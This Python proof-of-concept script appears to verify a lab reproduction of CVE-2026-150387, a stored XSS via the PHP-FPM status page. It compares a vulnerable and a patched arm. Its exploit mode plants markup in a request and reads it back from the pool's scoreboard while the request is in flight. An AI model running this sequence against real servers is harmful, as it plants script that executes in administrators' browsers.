#!/usr/bin/env python3
"""CVE-2026-150387 - replay the declared requests against a running arm and say whether it still
behaves the way the lane recorded.

    ./poc.py --arm vuln check                  # every fixture, one table, exit 0 iff all match
    ./poc.py --arm patched check
    ./poc.py --arm vuln exploit                # plant, then read the pool's memory, then the page
    ./poc.py --arm vuln --url http://127.0.0.1:8806 check    # the same replay through the gateway
    ./poc.py --arm vuln --print-request        # the literal requests the ledger quotes
    ./poc.py --arm vuln check --out /tmp/run   # write the artefacts a manifest can cite

Why the fixture list is imported and not written here
-----------------------------------------------------
`gen_store_entry.py` is the one source for the arms, the app's routes and the fixtures, so the
store entry's `tests:` block, the app's `src/routes.json` and this script's replay list are the
same table (the wall lab/php-129476 records - a lane whose PoC checked a literal that had drifted
from the store, so the run proved a string nobody deploys). `--check-sync` proves the store; this
script proves the victim answers the store's strings.

The rule that costs the most to get wrong is the one lab/php-150185 states: a PoC that recomputes
the expected answer from the code path under test passes for the wrong reason. So every assertion
here is against a committed artifact and not against a guess made on the spot:

  * a pool-script fixture is matched on `X-Lab-Query-Hex` - the hex of the query string the app was
    actually built from (gen_store_entry.plant_rows records it per fixture), and on
    `X-Lab-Script`, so a request answered by the wrong script cannot pass;
  * a `/status` fixture is matched on the FPM status body itself (`pool: www`, and for the JSON
    spellings a parseable document with the same pool name), because the answer comes from the pool
    and not from the app - that is what makes it the CVE's surface;
  * a `/status.html` fixture is matched on the sha256 of the served page against
    `web/<arm>/status.html.sha`, the file deploy.sh verified against the image. If the page the
    front end serves is not the page the lane committed, the A/B in the manifest is describing a
    file nobody is serving, which is lab/php-126714's "doc quoting an image's own byte count from a
    previous draft" caught at run time instead of in review.

`exploit` is the advisory's own two-step: one ordinary request whose query string carries markup,
then ask the pool what it remembers. `GET /status?json&full` answers the last request each worker
handled, so the planted request target comes back verbatim - that field is what the page then
inserts as HTML, and it is also the only field the 8.4.29 fix changes the rendering of. The
browser half (the vuln page's DOM contains the element and `document.title` becomes `1`; the
patched page's DOM contains the escaped text and the title is untouched) is recorded as
`rendered-<arm>.json` next to the transcript; if that file exists this script cross-checks it
against the same plant value, and if it does not the transcript says so instead of implying it ran.
"""

from __future__ import annotations

import argparse
import hashlib
import html
import json
import os
import subprocess
import sys
import tempfile
import time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)

import gen_store_entry as gen                                    # noqa: E402

REPO = os.path.dirname(os.path.dirname(HERE))
HOST_IP = "10.20.0.226"          # ff-apache02; address, not name (lab/apps/php.md's wall)
_SCRATCH = os.path.join(tempfile.gettempdir(), "ff-poc-150387")
os.makedirs(_SCRATCH, exist_ok=True)   # one scratch dir per run: headers and body of the last request


# --- the arm's URL ---------------------------------------------------------------------------------
def url_for(arm: str, override: str | None) -> str:
    if override:
        return override.rstrip("/")
    return gen.url(arm)          # http://10.20.0.226:8145 / :8146, from the same table


# --- one HTTP request, and the two shapes of answer ------------------------------------------------
def fire(url: str, slot: str = "main", headers: tuple[str, ...] = (),
         interface: str = "") -> subprocess.Popen:
    """Start a GET without waiting for the answer, and say where its answer will land.

    curl, not urllib: urllib percent-encodes the raw `<` a fixture carries, and the raw/`%3c`
    distinction is the whole content of variant 2. Three separate sinks - `-w %{http_code}` on
    stdout, `-D <file>` for the headers, `-o <file>` for the body - because the first version of this
    function asked curl to put the headers and the body on one stream and then split them on CRLF:
    Python's text mode had already folded every CRLF into a lone LF, so the split missed and the
    function raised "could not parse the response" on every fixture while the same curl on a
    terminal looked fine (lab/php-150185's poc.py splits the same way but reads bytes, which is why
    it never showed). One file pair per `slot` so two requests can be in flight at once, and hashing
    the body file is what makes the /status.html check a file hash and not a hash of a decode - the
    trailing newline the page ends with is part of the 22250 bytes.

    `interface` binds the client address. The gateway's classification is keyed on the source and
    memoised for `map_memo_ttl` seconds, so a replay that sends 28 requests from one address has the
    first request decide the answer for the other 27 - lab/php-150185's gw-ab.py records that 16 of
    its 18 first-version rows measured the memo rather than the rule. gw-ab.py gives every request
    its own address (127.0.1.N, all of 127.0.0.0/8 is local, so no `ip addr add` is needed); a plain
    replay leaves it empty.
    """
    extra = []
    if interface:
        extra += ["--interface", interface]
    for h in headers:
        extra += ["-H", h]
    return subprocess.Popen(
        ["curl", "-sS", "-g", "--max-time", "60", "-D", os.path.join(_SCRATCH, "headers." + slot),
         "-o", os.path.join(_SCRATCH, "body." + slot), "-w", "%{http_code}", *extra, url],
        stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)


def collect(proc: subprocess.Popen, slot: str = "main", want_body: bool = True) -> tuple[int, dict, str]:
    """Wait for a fired request and return (status, headers-lowercased, body)."""
    status = int(proc.communicate(timeout=90)[0].decode().strip())
    headers = {}
    raw = open(os.path.join(_SCRATCH, "headers." + slot), "rb").read().decode("utf-8", "replace")
    for line in raw.replace("\r\n", "\n").split("\n")[1:]:
        if ":" in line:
            key, _, value = line.partition(":")
            headers[key.strip().lower()] = value.strip()
    body = ""
    if want_body:
        body = open(os.path.join(_SCRATCH, "body." + slot), "rb").read().decode("utf-8", "replace")
    return status, headers, body


def request(url: str, want_body: bool = True, headers: tuple[str, ...] = (),
            interface: str = "") -> tuple[int, dict, str]:
    """GET and wait."""
    return collect(fire(url, "main", headers, interface), "main", want_body)


# --- check: every declared fixture, against the arm's own answer ----------------------------------
def body_sha(url: str) -> str:
    """sha256 of the exact bytes an origin returns - the form the lane's `.sha` files are written in."""
    path = os.path.join(_SCRATCH, "sha-body")
    subprocess.run(["curl", "-sS", "-g", "--max-time", "15", "-o", path, url],
                   capture_output=True, timeout=30, check=True)
    return hashlib.sha256(open(path, "rb").read()).hexdigest()


def plant_rows(arm: str) -> list[dict]:
    return gen.plant_rows()


def surface_targets(arm: str) -> list[str]:
    """The variant-1 fixtures, minus the ones that only exist as `gateway_prefixes` (the `.json`
    spellings the pool does not implement - lab/apps/php.md: a prefix is a claim, a fixture has to be
    a request the victim answers)."""
    out = []
    for uri in gen.surface_fixtures()["positive"]:
        path, _, query = uri.partition("?")
        if path == "/status.json":
            continue
        if path == "/status.html" and query and query != "x=1":
            continue
        out.append(uri)
    return out


def check(arm: str, url: str | None, out_dir: str | None) -> tuple[int, int, list[str]]:
    base = url_for(arm, url)
    rows: list[str] = []
    matched = total = 0

    for row in plant_rows(arm):
        total += 1
        status, headers, _body = request(base + row["uri"])
        got = headers.get("x-lab-query-hex", "")
        want = row["query_hex"]
        script = headers.get("x-lab-script", "")
        ok = status == 200 and got == want and script == row["script"]
        matched += ok
        rows.append("plant   {:5s} {:4s} {:2s} {:45s} want X-Lab-Query-Hex {} got {} ({})".format(
            "MATCH" if ok else "MISS", str(status),
            ("q" if row["param"] in ("q", "x") else row["param"])[:2],
            row["uri"][:45], want[:24] + "...", got[:24] + "..." if got else "-",
            script))

    for uri in surface_targets(arm):
        total += 1
        status, headers, body = request(base + uri)
        path = uri.partition("?")[0]
        if path == "/status":
            # answered by the pool itself, which is the point of the variant
            if "json" in uri.partition("?")[2]:
                ok = status == 200 and json.loads(body).get("pool") == gen.POOL_NAME
                detail = "json pool=" + str(json.loads(body).get("pool"))
            else:
                ok = status == 200 and body.startswith("pool:") and "www" in body.split("\n")[0]
                detail = body.split("\n")[0].strip()
        else:  # /status.html and its ?x=1 spelling: the page under test, by content hash
            want_sha = gen.status_page_sha(arm)
            got_sha = body_sha(base + uri)
            ok = status == 200 and got_sha == want_sha
            detail = "sha256 {} (web/{}.status.html.sha wants {})".format(
                got_sha[:16], arm, (want_sha or "")[:16])
        matched += ok
        rows.append("surface {:5s} {:4s} {:2s} {:45s} {}".format(
            "MATCH" if ok else "MISS", str(status), "", uri[:45], detail))

    transcript = "\n".join(["# {} {} @ {}".format(gen.CVE, arm, base)]
                           + rows
                           + ["", "{} of {} declared fixtures match on the {} arm".format(
                               matched, total, arm)]) + "\n"
    if out_dir:
        os.makedirs(out_dir, exist_ok=True)
        with open(os.path.join(out_dir, "check-{}.txt".format(arm)), "w") as fh:
            fh.write(transcript)
    return matched, total, rows


# --- exploit: plant, then read what the pool remembers ---------------------------------------------
PLANT = "/index.php?x=" + gen.PAYLOADS["details"]["raw"]
# The plant is taken from the fixture table rather than written here, so the request the exploit
# plants is one of the request targets the signature declares (an exploit whose plant and a PoC
# whose fixture disagree is lab/php-129476's wall). The `details` payload is the one
# probes/payload-execution.json measured as executing when status.html assigns it with innerHTML.
PLANT_SLEEP_MS = 1500          # how long the plant holds its worker - see the note in labapp.php


def extract_rows(body: str) -> list[dict]:
    """The rows of a /status?json&full document, as the fields status.html renders.

    Only rows that carry a request are returned: a worker that has never run a request reports `-`,
    which is the fact probes/request-uri-cap.json records and the reason the plant below is sent with
    X-Lab-Sleep-Ms - the field the CVE is about holds the request a worker is *running*, so a
    millisecond-long plant is over before anything can read it back.
    """
    try:
        doc = json.loads(body)
    except ValueError:
        return []
    return [{"pid": p.get("pid"), "state": p.get("state"), "script": p.get("script"),
             "request uri": p.get("request uri")}
            for p in doc.get("processes", []) if (p.get("request uri") or "-") != "-"]


def exploit(arm: str, url: str | None, out_dir: str | None) -> tuple[bool, str]:
    base = url_for(arm, url)
    lines = ["# {} exploit - the advisory's sequence, replayed against {}".format(gen.CVE, base),
             "# the fix is in the page, not in the endpoint, so this is run per arm",
             "# the plant holds its worker for {} ms (X-Lab-Sleep-Ms, src/labapp.php) so the".format(PLANT_SLEEP_MS),
             "# scoreboard can be read while the request is still the one that worker is running."]

    # 1. the plant: an ordinary request to an ordinary script, markup in the query string, fired
    #    in the background so step 2 can happen while it is still in flight.
    plant = fire(base + PLANT, "plant", ("X-Lab-Sleep-Ms: {}".format(PLANT_SLEEP_MS),))

    # 2. the pool's memory, read from another worker while the plant is running. `full` is what
    #    makes the page show the per-process fields, and it is the exact URL status.html requests.
    captured, rows = "", []
    for _ in range(12):
        time.sleep(0.15)
        _s, _h, body = request(base + "/status?json&full")
        rows = extract_rows(body)
        if any((r.get("request uri") or "") == PLANT for r in rows):
            captured = body
            break
    p_status, p_headers, _pb = collect(plant, "plant", want_body=False)
    lines += ["", "step 1  plant       GET {} -> {}  X-Lab-Script={} X-Lab-Query={} X-Lab-Query-Hex={}".format(
        PLANT, p_status, p_headers.get("x-lab-script", "-"), p_headers.get("x-lab-query", "-"),
        p_headers.get("x-lab-query-hex", "-"))]
    lines += ["", "step 2  pool memory GET /status?json&full while the plant runs -> {} rows".format(len(rows))]
    for r in rows:
        lines.append("          pid {:>3} {:8s} {:20s} {}".format(
            str(r["pid"]), str(r["state"]), str(r["script"])[:20], r["request uri"]))
    planted_seen = bool(captured)

    # 3. the page. Its own file hash says which arm this is; the DOM is the half that shows whether
    #    the remembered value became markup (8.4.26) or stayed text (8.4.29).
    want_sha = gen.status_page_sha(arm)
    got_sha = body_sha(base + "/status.html")
    lines += ["", "step 3  the page      GET /status.html -> sha256 {} ({})".format(
        got_sha, "matches the image" if got_sha == want_sha else "DIFFERS from the lane")]
    rendered_path = os.path.join(out_dir or HERE, "rendered-{}.json".format(arm))
    dom_ok = None
    if os.path.exists(rendered_path):
        rendered = json.load(open(rendered_path))
        lines.append("step 4  the DOM       {}".format(json.dumps(rendered, sort_keys=True)))
        dom_ok = (rendered.get("plant") == PLANT and rendered.get("status_html_sha") == got_sha)
        if arm == "vuln":
            became_element = ("<%s" % PLANT.split("<")[1].split("/")[0].split(" ")[0]) in \
                rendered.get("cell_html", "").lower()
            executed = rendered.get("document_title") == "1"
            lines.append("          the value became an element ({}), and the browser executed it: "
                         "document.title became {!r}".format(became_element, rendered.get("document_title")))
            dom_ok = dom_ok and became_element and executed
        else:
            escaped_expected = html.escape(PLANT, quote=False)
            escaped = escaped_expected in rendered.get("cell_html", "")
            lines.append("          the value stayed text: the cell holds {!r} ({}) and document.title "
                         "is {!r}".format(escaped_expected, "as the 8.4.29 fix intends"
                                          if escaped else "NOT as the fix intends",
                                          rendered.get("document_title")))
            dom_ok = dom_ok and escaped and rendered.get("document_title") != "1"
    else:
        lines.append("step 4  the DOM       no rendered-{}.json in this run; the browser half is "
                     "captured separately (the command is in run-command.txt)".format(arm))

    ok = got_sha == want_sha and planted_seen and (dom_ok is not False)
    lines += ["", "verdict {}: plant remembered by the pool, page is the arm's own file{}".format(
        "OK" if ok else "NOT PROVEN",
        "" if dom_ok is not None else " (DOM half not captured)")]
    text = "\n".join(lines) + "\n"
    if out_dir:
        os.makedirs(out_dir, exist_ok=True)
        with open(os.path.join(out_dir, "exploit-{}.txt".format(arm)), "w") as fh:
            fh.write(text)
        if captured:
            with open(os.path.join(out_dir, "status-while-planted-{}.json".format(arm)), "w") as fh:
                fh.write(captured if captured.endswith("\n") else captured + "\n")
    return ok, text


# --- print-request: the literal requests the ledger quotes -----------------------------------------
def print_request(arm: str, url: str | None, target: str | None) -> str:
    base = url_for(arm, url)
    targets = [target] if target else [PLANT, "/status", "/status?json&full", "/status.html"]
    out = ["# curl requests for CVE-2026-150387 on the {} arm ({})".format(arm, base)]
    for t in targets:
        # `-g` (globoff) is not cosmetic: without it curl treats `[`/`]`/`{`/`}` in a fixture as a
        # glob and sends a different request than the one the store declares.
        out.append("curl -sS -g '{}{}' -D- -o /dev/null   # headers only".format(base, t))
        out.append("curl -sS -g '{}{}'".format(base, t))
    return "\n".join(out) + "\n"


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--arm", choices=sorted(a["role"] for a in gen.ARMS), default="vuln")
    ap.add_argument("--url", help="override the arm's base URL (e.g. the gateway's listener)")
    ap.add_argument("--out", help="directory to write the run artefacts into")
    ap.add_argument("command", choices=("check", "exploit", "print-request"))
    ap.add_argument("target", nargs="?", help="target for print-request")
    args = ap.parse_args(argv)

    if args.command == "print-request":
        sys.stdout.write(print_request(args.arm, args.url, args.target))
        return 0
    if args.command == "check":
        matched, total, _rows = check(args.arm, args.url, args.out)
        print("{} of {} declared fixtures match on the {} arm".format(matched, total, args.arm))
        return 0 if matched == total else 1
    ok, text = exploit(args.arm, args.url, args.out)
    print(text)
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
